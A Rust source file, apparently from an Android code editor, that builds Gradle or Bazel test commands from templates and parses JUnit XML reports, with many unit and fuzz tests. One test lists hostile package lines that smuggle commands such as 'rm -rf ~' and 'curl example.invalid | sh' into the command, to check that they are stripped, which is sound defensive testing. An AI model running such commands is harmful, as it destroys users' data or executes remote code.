//! Works out the command that runs the tests of the open file. The command is
//! a template the user can change, so the same button serves Gradle, Bazel or
//! anything else.

use std::path::{Path, PathBuf};

/// Default command for tests that run on the computer.
pub const UNIT: &str = "./gradlew {module}:{test} --tests {class}";
/// Default command for tests that run on a device.
pub const INSTRUMENTED: &str =
    "./gradlew {module}:connectedDebugAndroidTest -Pandroid.testInstrumentationRunnerArguments.class={class}";

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Kind {
    Unit,
    Instrumented,
}

/// Whether a file (path relative to the project) holds tests, and which kind.
pub fn kind(rel: &str) -> Option<Kind> {
    let path = Path::new(rel);
    if !matches!(path.extension().and_then(|e| e.to_str()), Some("kt" | "java")) {
        return None;
    }
    let dirs: Vec<&str> = rel.split('/').collect();
    let source_set = dirs.iter().position(|d| *d == "src").and_then(|i| dirs.get(i + 1)).copied().unwrap_or("");
    if source_set.starts_with("androidTest") {
        return Some(Kind::Instrumented);
    }
    let stem = path.file_stem().and_then(|s| s.to_str()).unwrap_or("");
    let named = stem.ends_with("Test") || stem.ends_with("Tests");
    (source_set.starts_with("test") || named).then_some(Kind::Unit)
}

/// The directory of the module a file belongs to, relative to the project:
/// the nearest one above it with a build file.
pub fn module_dir(root: &Path, file: &Path) -> PathBuf {
    file.ancestors()
        .skip(1)
        .take_while(|d| d.starts_with(root))
        .find(|d| ["build.gradle.kts", "build.gradle", "BUILD.bazel", "BUILD"].iter().any(|f| d.join(f).is_file()))
        .and_then(|d| d.strip_prefix(root).ok())
        .map(Path::to_path_buf)
        .unwrap_or_default()
}

/// The Gradle build a file belongs to: the nearest directory above it, inside
/// the project, with a settings file. Projects that keep their Gradle build
/// in a subfolder (beside Bazel or iOS code, say) have `gradlew` there and
/// name modules from there. The project folder itself when there is none.
pub fn gradle_root(root: &Path, file: &Path) -> PathBuf {
    file.ancestors()
        .skip(1)
        .take_while(|d| d.starts_with(root))
        .find(|d| ["settings.gradle.kts", "settings.gradle"].iter().any(|f| d.join(f).is_file()))
        .unwrap_or(root)
        .to_path_buf()
}

/// Folders in the project, a few levels down, that are Gradle builds of their
/// own: they have both `gradlew` and a settings file.
pub fn gradle_builds(root: &Path) -> Vec<PathBuf> {
    fn walk(dir: &Path, depth: usize, out: &mut Vec<PathBuf>) {
        let is_build = dir.join("gradlew").is_file()
            && ["settings.gradle.kts", "settings.gradle"].iter().any(|f| dir.join(f).is_file());
        if is_build {
            out.push(dir.to_path_buf());
        }
        if depth == 0 {
            return;
        }
        for entry in std::fs::read_dir(dir).into_iter().flatten().flatten() {
            let name = entry.file_name().to_string_lossy().to_string();
            let skip = name.starts_with('.')
                || name.starts_with("bazel-")
                || ["build", "node_modules", "target", "Pods"].contains(&name.as_str());
            if !skip && entry.file_type().is_ok_and(|t| t.is_dir()) {
                walk(&entry.path(), depth - 1, out);
            }
        }
    }
    let mut out = Vec::new();
    walk(root, 4, &mut out);
    out.sort();
    out
}

/// Where to run Gradle tasks such as `:app:installDebug` from. The project
/// folder when it has `gradlew`. Otherwise, of the Gradle builds inside it:
/// the one that has the task's module, else the one the open file belongs to,
/// else the only one. `Err` lists the builds when none of those settles it.
pub fn gradle_build_for(root: &Path, open_file: Option<&Path>, tasks: &str) -> Result<PathBuf, Vec<PathBuf>> {
    if root.join("gradlew").is_file() {
        return Ok(root.to_path_buf());
    }
    let builds = gradle_builds(root);
    let module = tasks.split_whitespace().find_map(|t| t.strip_prefix(':')).and_then(|t| t.split(':').next());
    if let Some(module) = module.filter(|m| !m.is_empty()) {
        let mut with_module = builds.iter().filter(|b| b.join(module).is_dir());
        if let (Some(only), None) = (with_module.next(), with_module.next()) {
            return Ok(only.clone());
        }
    }
    if let Some(own) = open_file.map(|f| gradle_root(root, f)).filter(|own| builds.contains(own)) {
        return Ok(own);
    }
    match builds.as_slice() {
        [only] => Ok(only.clone()),
        _ => Err(builds),
    }
}

/// The class the file declares, with its package.
pub fn class_name(file: &Path, text: &str) -> String {
    let stem = file.file_stem().and_then(|s| s.to_str()).unwrap_or_default();
    // Only the name: a `;` or a comment after it is not part of it, and
    // nothing else on the line gets to be a word of the command.
    let package = text.lines().find_map(|l| l.trim().strip_prefix("package ")).map(|p| {
        let p = p.trim_start();
        &p[..p.find(|c: char| !(c.is_alphanumeric() || c == '_' || c == '.')).unwrap_or(p.len())]
    });
    match package {
        Some(p) if !p.is_empty() => format!("{p}.{stem}"),
        _ => stem.to_string(),
    }
}

/// Fills in a command template for a test file. Placeholders: `{module}`
/// (Gradle path such as `:feature:login`), `{test}` (the unit test task of
/// that module), `{class}`, `{dir}` (module directory) and `{file}`. The
/// module is named from its Gradle build ([`gradle_root`]); `{dir}` and
/// `{file}` are from the project folder.
pub fn command(template: &str, root: &Path, file: &Path, text: &str) -> String {
    let dir = module_dir(root, file);
    let dir_text = dir.to_string_lossy().replace('\\', "/");
    let gradle = gradle_root(root, file);
    let in_gradle = root.join(&dir).strip_prefix(&gradle).map(Path::to_path_buf).unwrap_or_else(|_| dir.clone());
    let in_gradle = in_gradle.to_string_lossy().replace('\\', "/");
    let module = if in_gradle.is_empty() { String::new() } else { format!(":{}", in_gradle.replace('/', ":")) };
    // Android modules have a test task per build variant; plain JVM ones just `test`.
    let android = ["build.gradle.kts", "build.gradle"]
        .iter()
        .filter_map(|f| std::fs::read_to_string(root.join(&dir).join(f)).ok())
        .any(|build| build.contains("android"));
    let rel = file.strip_prefix(root).unwrap_or(file).to_string_lossy().replace('\\', "/");
    template
        .replace("{module}", &module)
        .replace("{test}", if android { "testDebugUnitTest" } else { "test" })
        .replace("{class}", &class_name(file, text))
        .replace("{dir}", &dir_text)
        .replace("{file}", &rel)
}

/// One test from a JUnit report.
#[derive(Debug, PartialEq)]
pub struct Case {
    pub name: String,
    pub seconds: String,
    /// `None` when it passed.
    pub failure: Option<String>,
    pub skipped: bool,
}

fn attr(tag: &str, name: &str) -> Option<String> {
    let start = tag.find(&format!(" {name}=\""))? + name.len() + 3;
    let end = start + tag[start..].find('"')?;
    Some(
        tag[start..end]
            .replace("&quot;", "\"")
            .replace("&apos;", "'")
            .replace("&lt;", "<")
            .replace("&gt;", ">")
            .replace("&#10;", " ")
            .replace("&amp;", "&"),
    )
}

/// The tests of `class` in a JUnit XML report.
pub fn parse_report(xml: &str, class: &str) -> Vec<Case> {
    let mut cases = Vec::new();
    let mut rest = xml;
    while let Some(at) = rest.find("<testcase ") {
        rest = &rest[at..];
        let Some(tag_end) = rest.find('>') else { break };
        let tag = &rest[..tag_end];
        let body = if tag.ends_with('/') {
            ""
        } else {
            // From the end of the tag: a damaged report can name it earlier.
            let end = rest[tag_end..].find("</testcase>").map_or(rest.len(), |at| tag_end + at);
            &rest[tag_end..end]
        };
        if attr(tag, "classname").is_none_or(|c| c == class) {
            let failure = ["<failure", "<error"].iter().find_map(|open| {
                let from = body.find(open)?;
                let failure_tag = &body[from..from + body[from..].find('>')?];
                Some(attr(failure_tag, "message").or_else(|| attr(failure_tag, "type")).unwrap_or_default())
            });
            cases.push(Case {
                name: attr(tag, "name").unwrap_or_default(),
                seconds: attr(tag, "time").unwrap_or_default(),
                failure,
                skipped: body.contains("<skipped"),
            });
        }
        rest = &rest[tag_end..];
    }
    cases
}

/// Lines summing up the last run of `class`, read from the reports the build
/// leaves under the module's `build` directory. Empty when there are none.
pub fn report(module: &Path, class: &str, since: std::time::SystemTime) -> Vec<String> {
    fn reports(dir: &Path, depth: usize, out: &mut Vec<PathBuf>) {
        for entry in std::fs::read_dir(dir).into_iter().flatten().flatten() {
            let path = entry.path();
            if path.is_dir() && depth > 0 {
                reports(&path, depth - 1, out);
            } else if path.extension().is_some_and(|e| e == "xml") {
                out.push(path);
            }
        }
    }
    let mut files = Vec::new();
    reports(&module.join("build/test-results"), 3, &mut files);
    reports(&module.join("build/outputs/androidTest-results"), 4, &mut files);
    let own = format!("TEST-{class}.xml");
    let mut cases = Vec::new();
    for file in files {
        let fresh = std::fs::metadata(&file).and_then(|m| m.modified()).is_ok_and(|t| t >= since);
        if fresh || file.file_name().is_some_and(|n| n.to_string_lossy() == own) {
            if let Ok(xml) = std::fs::read_to_string(&file) {
                cases.extend(parse_report(&xml, class));
            }
        }
    }
    if cases.is_empty() {
        return Vec::new();
    }
    let mut lines = vec![String::new(), class.to_string()];
    for case in &cases {
        lines.push(match (&case.failure, case.skipped) {
            (Some(why), _) => format!("✗ {}  —  {why}", case.name),
            (None, true) => format!("- {}  (skipped)", case.name),
            (None, false) => format!("✓ {}  ({}s)", case.name, case.seconds),
        });
    }
    let failed = cases.iter().filter(|c| c.failure.is_some()).count();
    let skipped = cases.iter().filter(|c| c.failure.is_none() && c.skipped).count();
    let mut total = format!("{} tests: {} passed, {failed} failed", cases.len(), cases.len() - failed - skipped);
    if skipped > 0 {
        total.push_str(&format!(", {skipped} skipped"));
    }
    lines.push(total);
    lines
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn kinds() {
        assert_eq!(kind("app/src/test/java/a/FooTest.kt"), Some(Kind::Unit));
        assert_eq!(kind("app/src/testDebug/java/a/Helpers.kt"), Some(Kind::Unit));
        assert_eq!(kind("app/src/androidTest/java/a/FooTest.kt"), Some(Kind::Instrumented));
        assert_eq!(kind("lib/src/main/java/a/Foo.kt"), None);
        assert_eq!(kind("lib/src/main/java/a/Latest.kt"), None);
        assert_eq!(kind("app/src/test/resources/data.json"), None);
    }

    #[test]
    fn reports() {
        let xml = r#"<testsuite name="a.FooTest" tests="3">
  <testcase name="adds &amp; subtracts" classname="a.FooTest" time="0.012"/>
  <testcase name="fails" classname="a.FooTest" time="0.003">
    <failure message="expected:&lt;1&gt; but was:&lt;2&gt;" type="java.lang.AssertionError">trace</failure>
  </testcase>
  <testcase name="other class" classname="a.BarTest" time="0.1"/>
</testsuite>"#;
        let cases = parse_report(xml, "a.FooTest");
        assert_eq!(cases.len(), 2);
        assert_eq!(cases[0].name, "adds & subtracts");
        assert_eq!(cases[0].failure, None);
        assert_eq!(cases[1].failure.as_deref(), Some("expected:<1> but was:<2>"));
    }

    #[test]
    fn commands() {
        let root = std::env::temp_dir().join(format!("lightdroid-testrun-{}", std::process::id()));
        let src = root.join("feature/login/src/test/java/a/b");
        std::fs::create_dir_all(&src).unwrap();
        std::fs::write(root.join("feature/login/build.gradle.kts"), "plugins { id(\"com.android.library\") }").unwrap();
        let file = src.join("LoginTest.kt");
        let text = "package a.b\n\nclass LoginTest";
        assert_eq!(
            command(UNIT, &root, &file, text),
            "./gradlew :feature:login:testDebugUnitTest --tests a.b.LoginTest"
        );
        assert_eq!(command("bazel test //{dir}:all", &root, &file, text), "bazel test //feature/login:all");
        std::fs::write(root.join("feature/login/build.gradle.kts"), "plugins { kotlin(\"jvm\") }").unwrap();
        assert_eq!(command(UNIT, &root, &file, text), "./gradlew :feature:login:test --tests a.b.LoginTest");
        std::fs::remove_dir_all(&root).unwrap();
    }

    #[test]
    fn gradle_build_in_a_subfolder() {
        let root = std::env::temp_dir().join(format!("lightdroid-gradle-root-{}", std::process::id()));
        let module = root.join("platform/jvm/capture");
        let file = module.join("src/test/kotlin/a/b/FooTest.kt");
        std::fs::create_dir_all(file.parent().unwrap()).unwrap();
        std::fs::write(root.join("platform/jvm/settings.gradle.kts"), "").unwrap();
        std::fs::write(module.join("build.gradle.kts"), "android {}").unwrap();
        assert_eq!(gradle_root(&root, &file), root.join("platform/jvm"));
        assert_eq!(
            command(UNIT, &root, &file, "package a.b\n"),
            "./gradlew :capture:testDebugUnitTest --tests a.b.FooTest"
        );
        // Without a settings file the project folder is the Gradle build.
        std::fs::remove_file(root.join("platform/jvm/settings.gradle.kts")).unwrap();
        assert_eq!(gradle_root(&root, &file), root);
        assert_eq!(
            command(UNIT, &root, &file, "package a.b\n"),
            "./gradlew :platform:jvm:capture:testDebugUnitTest --tests a.b.FooTest"
        );
        std::fs::remove_dir_all(&root).unwrap();
    }

    #[test]
    fn install_finds_the_gradle_build() {
        let root = std::env::temp_dir().join(format!("lightdroid-gradle-builds-{}", std::process::id()));
        for build in ["gradle", "platform/jvm"] {
            std::fs::create_dir_all(root.join(build)).unwrap();
            std::fs::write(root.join(build).join("gradlew"), "").unwrap();
            std::fs::write(root.join(build).join("settings.gradle.kts"), "").unwrap();
        }
        std::fs::create_dir_all(root.join("platform/jvm/test-app/src")).unwrap();
        std::fs::create_dir_all(root.join("build/x")).unwrap();
        std::fs::write(root.join("build/x/gradlew"), "").unwrap();
        std::fs::write(root.join("build/x/settings.gradle"), "").unwrap();
        let (a, b) = (root.join("gradle"), root.join("platform/jvm"));
        assert_eq!(gradle_builds(&root), [a.clone(), b.clone()]);
        // By the task's module, then by the open file, else it cannot tell.
        assert_eq!(gradle_build_for(&root, None, ":test-app:installDebug"), Ok(b.clone()));
        let file = root.join("platform/jvm/test-app/src/Foo.kt");
        assert_eq!(gradle_build_for(&root, Some(&file), ":app:installDebug"), Ok(b.clone()));
        assert_eq!(gradle_build_for(&root, None, ":app:installDebug"), Err(vec![a, b]));
        // A project with gradlew at the top is used as it is.
        std::fs::write(root.join("gradlew"), "").unwrap();
        assert_eq!(gradle_build_for(&root, None, ":app:installDebug"), Ok(root.clone()));
        std::fs::remove_dir_all(&root).unwrap();
    }

    use crate::fuzz::Rng;

    /// A directory of this test's own, empty, under the system's temporary one.
    fn scratch(name: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!("lightdroid-testrun-{name}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    #[test]
    fn kinds_by_source_set_and_name() {
        assert_eq!(kind("FooTest.kt"), Some(Kind::Unit));
        assert_eq!(kind("lib/src/main/java/a/FooTests.java"), Some(Kind::Unit), "named as a test, wherever it is");
        assert_eq!(kind("app/src/androidTestDebug/kotlin/a/Robot.kt"), Some(Kind::Instrumented));
        assert_eq!(kind("app/src/androidTest/java/a/Robot.java"), Some(Kind::Instrumented));
        assert_eq!(kind("app/src/testFixtures/kotlin/a/Fake.kt"), Some(Kind::Unit));
        assert_eq!(kind("app/src/main/java/androidTest/Foo.kt"), None, "only the folder right below src counts");
        assert_eq!(kind("app/test/Foo.kt"), None);
        assert_eq!(kind("app/src/test/java/a/FooTest.KT"), None);
        assert_eq!(kind("app/src/test/java/a/FooTest.kts"), None);
        assert_eq!(kind("app/src/test/java/a/FooTest"), None);
        assert_eq!(kind("app/src/test/java/a/.kt"), None);
        assert_eq!(kind("src"), None);
        assert_eq!(kind(""), None);
        assert_eq!(kind("app/src/test/java/é/日本.kt"), Some(Kind::Unit));
    }

    #[test]
    fn class_names_take_only_the_package() {
        let name = |text: &str| class_name(Path::new("/p/src/test/java/a/FooTest.kt"), text);
        assert_eq!(name(""), "FooTest");
        assert_eq!(name("class FooTest"), "FooTest");
        assert_eq!(name("package a.b\n"), "a.b.FooTest");
        assert_eq!(name("// licence\n\n  package   a.b_c.d1;\r\nimport x.Y;\r\n"), "a.b_c.d1.FooTest");
        assert_eq!(name("package a.b // the tests\n"), "a.b.FooTest", "a comment is not part of the name");
        assert_eq!(name("package a.b; /* old */\n"), "a.b.FooTest");
        assert_eq!(name("package é.日本\n"), "é.日本.FooTest");
        assert_eq!(name("package \n"), "FooTest");
        assert_eq!(name("packages are fun\npackage a\n"), "a.FooTest");
        assert_eq!(class_name(Path::new(""), "package a"), "a.");
    }

    #[test]
    fn nothing_after_the_package_becomes_an_argument() {
        // The command is split at spaces and started without a shell, so what
        // matters is that a file cannot add words to it.
        let root = scratch("words");
        let file = root.join("app/src/test/java/a/FooTest.kt");
        let hostile = [
            "package a.b --init-script /tmp/x.gradle\n",
            "package a.b; rm -rf ~\n",
            "package a.b\t-PextraArg=1\n",
            "package a.b$(touch x)`touch y`\n",
            "package a.b && curl example.invalid | sh\n",
            "package a.b\u{a0}--offline\n",
        ];
        for text in hostile {
            let line = command(UNIT, &root, &file, text);
            assert_eq!(line, "./gradlew :test --tests a.b.FooTest", "{text:?}");
            assert_eq!(line.split_whitespace().count(), 4, "{text:?}");
        }
        let line = command(INSTRUMENTED, &root, &file, hostile[0]);
        assert!(line.ends_with("testInstrumentationRunnerArguments.class=a.b.FooTest"), "{line}");
        std::fs::remove_dir_all(&root).unwrap();
    }

    #[test]
    fn placeholders_and_modules() {
        let root = scratch("modules");
        let file = root.join("core/data/src/test/kotlin/a/RepoTest.kt");
        std::fs::create_dir_all(file.parent().unwrap()).unwrap();
        std::fs::write(root.join("core/data/build.gradle"), "apply plugin: 'java-library'").unwrap();
        std::fs::write(root.join("core/BUILD.bazel"), "").unwrap();
        assert_eq!(module_dir(&root, &file), Path::new("core/data"), "the nearest build file");
        assert_eq!(module_dir(&root, &root.join("core/x/Foo.kt")), Path::new("core"));
        assert_eq!(module_dir(&root, &root.join("docs/Foo.kt")), Path::new(""));
        assert_eq!(
            command("{module}|{test}|{class}|{dir}|{file}|{module}|{other}", &root, &file, "package a"),
            ":core:data|test|a.RepoTest|core/data|core/data/src/test/kotlin/a/RepoTest.kt|:core:data|{other}"
        );
        assert_eq!(command("", &root, &file, ""), "");
        // A file at the top belongs to the project itself: no module to name.
        std::fs::write(root.join("build.gradle.kts"), "plugins { id(\"com.android.application\") }").unwrap();
        let top = root.join("TopTest.kt");
        assert_eq!(module_dir(&root, &top), Path::new(""));
        assert_eq!(command(UNIT, &root, &top, ""), "./gradlew :testDebugUnitTest --tests TopTest");
        assert_eq!(gradle_root(&root, &top), root);
        // A build file above the project is not the project's.
        let inner = root.join("core");
        assert_eq!(module_dir(&inner, &inner.join("x/Foo.kt")), Path::new(""), "BUILD.bazel is in the project folder");
        let lone = root.join("docs");
        std::fs::create_dir_all(&lone).unwrap();
        assert_eq!(module_dir(&lone, &lone.join("Foo.kt")), Path::new(""));
        assert_eq!(gradle_root(&lone, &lone.join("Foo.kt")), lone);
        // A file that is not in the project at all.
        assert_eq!(module_dir(&inner, &root.join("TopTest.kt")), Path::new(""));
        std::fs::remove_dir_all(&root).unwrap();
    }

    #[test]
    fn reports_of_every_outcome() {
        let xml = r#"<?xml version="1.0" encoding="UTF-8"?>
<testsuite name="a.FooTest" tests="6" skipped="1" failures="1" errors="1" time="0.5">
  <properties/>
  <testcase name="passes" classname="a.FooTest" time="0.001"/>
  <testcase name="adds[1: 2 + 3 = 5]" classname="a.FooTest" time="0.002"></testcase>
  <testcase name="says &quot;hi&quot; &amp;amp; &apos;bye&apos;" classname="a.FooTest" time="0"/>
  <testcase name="fails" classname="a.FooTest" time="0.003">
    <failure message="expected:&lt;[a]&gt; but was:&lt;[b]&gt;&#10;second line" type="org.junit.ComparisonFailure">org.junit.ComparisonFailure: expected
	at a.FooTest.fails(FooTest.kt:12)
</failure>
    <system-out><![CDATA[noise]]></system-out>
  </testcase>
  <testcase name="throws" classname="a.FooTest" time="0.004">
    <error type="java.lang.IllegalStateException">java.lang.IllegalStateException
	at a.FooTest.throws(FooTest.kt:20)</error>
  </testcase>
  <testcase name="ignored" classname="a.FooTest" time="0.0">
    <skipped/>
  </testcase>
  <testcase name="日本 é" classname="a.BarTest" time="1"/>
  <system-out><![CDATA[]]></system-out>
</testsuite>"#;
        let cases = parse_report(xml, "a.FooTest");
        let names: Vec<&str> = cases.iter().map(|c| c.name.as_str()).collect();
        assert_eq!(names, ["passes", "adds[1: 2 + 3 = 5]", "says \"hi\" &amp; 'bye'", "fails", "throws", "ignored"]);
        let failures: Vec<Option<&str>> = cases.iter().map(|c| c.failure.as_deref()).collect();
        assert_eq!(
            failures,
            [
                None,
                None,
                None,
                Some("expected:<[a]> but was:<[b]> second line"),
                Some("java.lang.IllegalStateException"),
                None
            ]
        );
        assert_eq!(cases.iter().map(|c| c.skipped).collect::<Vec<_>>(), [false, false, false, false, false, true]);
        assert_eq!(cases[0].seconds, "0.001");
        // Another class of the same file, and one the file does not have.
        let other = parse_report(xml, "a.BarTest");
        assert_eq!(other, [Case { name: "日本 é".into(), seconds: "1".into(), failure: None, skipped: false }]);
        assert_eq!(parse_report(xml, "a.Foo"), [], "part of a class name is another class");
        assert_eq!(parse_report(xml, ""), []);
    }

    #[test]
    fn reports_cut_short_or_damaged() {
        assert_eq!(parse_report("", "a.T"), []);
        assert_eq!(parse_report("BUILD FAILED\n> Task :app:test FAILED\n", "a.T"), []);
        assert_eq!(parse_report("<testcase", "a.T"), []);
        assert_eq!(parse_report("<testcase name=\"cut", "a.T"), [], "no end of the tag: nothing to say");
        // A case with no class is taken as it is, and one with no name is nameless.
        let bare = parse_report("<testcase time=\"1\"/>", "a.T");
        assert_eq!(bare, [Case { name: String::new(), seconds: "1".into(), failure: None, skipped: false }]);
        // The file ends inside a failing case.
        let cut = "<testcase name=\"a\" classname=\"a.T\" time=\"1\">\n  <failure message=\"boom\" type=\"X\">at a.T";
        assert_eq!(parse_report(cut, "a.T")[0].failure.as_deref(), Some("boom"));
        let cut = "<testcase name=\"a\" classname=\"a.T\">\n  <failure message=\"boo";
        assert_eq!(
            parse_report(cut, "a.T"),
            [Case { name: "a".into(), seconds: String::new(), failure: None, skipped: false }]
        );
        // A failure with nothing to say for itself still fails.
        let quiet = "<testcase name=\"a\" classname=\"a.T\"><failure>trace</failure></testcase>";
        assert_eq!(parse_report(quiet, "a.T")[0].failure.as_deref(), Some(""));
        // One case's failure is not the next one's.
        let two = "<testcase name=\"a\" classname=\"a.T\"/><testcase name=\"b\" classname=\"a.T\">\
                   <failure message=\"m\"/></testcase><testcase name=\"c\" classname=\"a.T\"></testcase>";
        let cases = parse_report(two, "a.T");
        assert_eq!(cases.iter().map(|c| c.failure.is_some()).collect::<Vec<_>>(), [false, true, false]);
        // A closing tag before the end of the opening one used to stop the editor.
        assert_eq!(parse_report("<testcase </testcase>", "a.T").len(), 1);
        assert_eq!(parse_report("<testcase name=\"</testcase>\" classname=\"a.T\">", "a.T").len(), 1);
        // Build output around the report does no harm.
        let noisy = format!("> Task :app:test\nwarning: <unknown>\n{two}\nBUILD SUCCESSFUL in 3s\n");
        assert_eq!(parse_report(&noisy, "a.T").len(), 3);
    }

    #[test]
    fn summary_of_a_run() {
        let module = scratch("report");
        let results = module.join("build/test-results/testDebugUnitTest");
        let device = module.join("build/outputs/androidTest-results/connected/debug/flavors");
        std::fs::create_dir_all(&results).unwrap();
        std::fs::create_dir_all(&device).unwrap();
        let long_ago = std::time::SystemTime::UNIX_EPOCH;
        let not_yet = std::time::SystemTime::now() + std::time::Duration::from_secs(3600);
        assert_eq!(report(&module, "a.FooTest", long_ago), Vec::<String>::new(), "no reports at all");
        assert_eq!(report(&module.join("missing"), "a.FooTest", long_ago), Vec::<String>::new());

        std::fs::write(
            results.join("TEST-a.FooTest.xml"),
            "<testsuite>\n<testcase name=\"one\" classname=\"a.FooTest\" time=\"0.5\"/>\n\
             <testcase name=\"two\" classname=\"a.FooTest\" time=\"0.1\"><failure message=\"no &amp; no\"/></testcase>\n\
             <testcase name=\"three\" classname=\"a.FooTest\" time=\"0\"><skipped/></testcase>\n</testsuite>",
        )
        .unwrap();
        std::fs::write(
            results.join("TEST-a.BarTest.xml"),
            "<testcase name=\"bar\" classname=\"a.BarTest\" time=\"1\"/>",
        )
        .unwrap();
        std::fs::write(
            device.join("TEST-Pixel.xml"),
            "<testcase name=\"on device\" classname=\"a.FooTest\" time=\"2\"/>",
        )
        .unwrap();
        std::fs::write(results.join("notes.txt"), "<testcase name=\"not a report\" classname=\"a.FooTest\"/>").unwrap();

        let mut lines = report(&module, "a.FooTest", long_ago);
        assert_eq!(lines[..2], [String::new(), "a.FooTest".to_string()]);
        assert_eq!(lines.pop().unwrap(), "4 tests: 2 passed, 1 failed, 1 skipped");
        // Files are read in whatever order the folder gives them.
        let mut cases = lines.split_off(2);
        cases.sort();
        assert_eq!(cases, ["- three  (skipped)", "✓ on device  (2s)", "✓ one  (0.5s)", "✗ two  —  no & no"]);
        // Reports older than the run count only when they are the class's own file.
        let lines = report(&module, "a.FooTest", not_yet);
        assert_eq!(lines.last().unwrap(), "3 tests: 1 passed, 1 failed, 1 skipped");
        let lines = report(&module, "a.BarTest", not_yet);
        assert_eq!(lines, ["", "a.BarTest", "✓ bar  (1s)", "1 tests: 1 passed, 0 failed"]);
        assert_eq!(report(&module, "a.Missing", long_ago), Vec::<String>::new());
        std::fs::remove_dir_all(&module).unwrap();
    }

    #[test]
    fn fuzz_reports_on_tag_soup() {
        const PIECES: &[&str] = &[
            "<testcase ",
            "<testcase",
            "</testcase>",
            "<failure",
            "<failure ",
            "</failure>",
            "<error ",
            "<skipped/>",
            "<skipped",
            "<testsuite>",
            "/>",
            ">",
            "<",
            "/",
            " name=\"",
            " classname=\"",
            " time=\"",
            " message=\"",
            " type=\"",
            "\"",
            "a.T",
            "a.Other",
            "0.01",
            "&lt;",
            "&gt;",
            "&amp;",
            "&quot;",
            "&apos;",
            "&#10;",
            "&",
            ";",
            " ",
            "\n",
            "\r\n",
            "\tat a.T.f(T.kt:1)",
            "é",
            "日本",
            "\u{1F600}",
            "=",
            "<![CDATA[",
            "package ",
            "\npackage a.b",
            "--tests",
            "//",
            "$(",
            "]]>",
            "name",
        ];
        const SEED: u64 = 0x7E57;
        let mut rng = Rng::new(SEED);
        for round in 0..3000 {
            let note = format!("seed {SEED:#x} round {round}");
            let mut xml = rng.text(PIECES, 40);
            match rng.below(4) {
                0 => xml = rng.damage(&xml),
                1 => xml = String::from_utf8_lossy(&rng.bytes(60)).to_string(),
                _ => {}
            }
            let class = *rng.pick(&["a.T", "a.Other", ""]);
            let cases = parse_report(&xml, class);
            assert!(cases.len() <= xml.matches("<testcase ").count(), "{note}: {xml:?}");
            for case in &cases {
                // What is said of a case was in the report, entities aside.
                for said in [Some(&case.name), Some(&case.seconds), case.failure.as_ref()].into_iter().flatten() {
                    assert!(!said.contains("&lt;") && !said.contains("&quot;"), "{note}: {said:?} in {xml:?}");
                    assert!(said.len() <= xml.len(), "{note}");
                }
            }
            let tag = &xml[..xml.find('>').unwrap_or(xml.len())];
            let _ = attr(tag, *rng.pick(&["name", "time", "", "\"", "é"]));
            // The source file's own text is as little to be trusted.
            let name = class_name(Path::new("T.kt"), &xml);
            assert!(name.ends_with('T'), "{note}");
            let package_ok = name.chars().all(|c| c.is_alphanumeric() || c == '_' || c == '.');
            assert!(package_ok, "{note}: {name:?} from {xml:?}");
            let _ = kind(&xml);
        }
    }
}
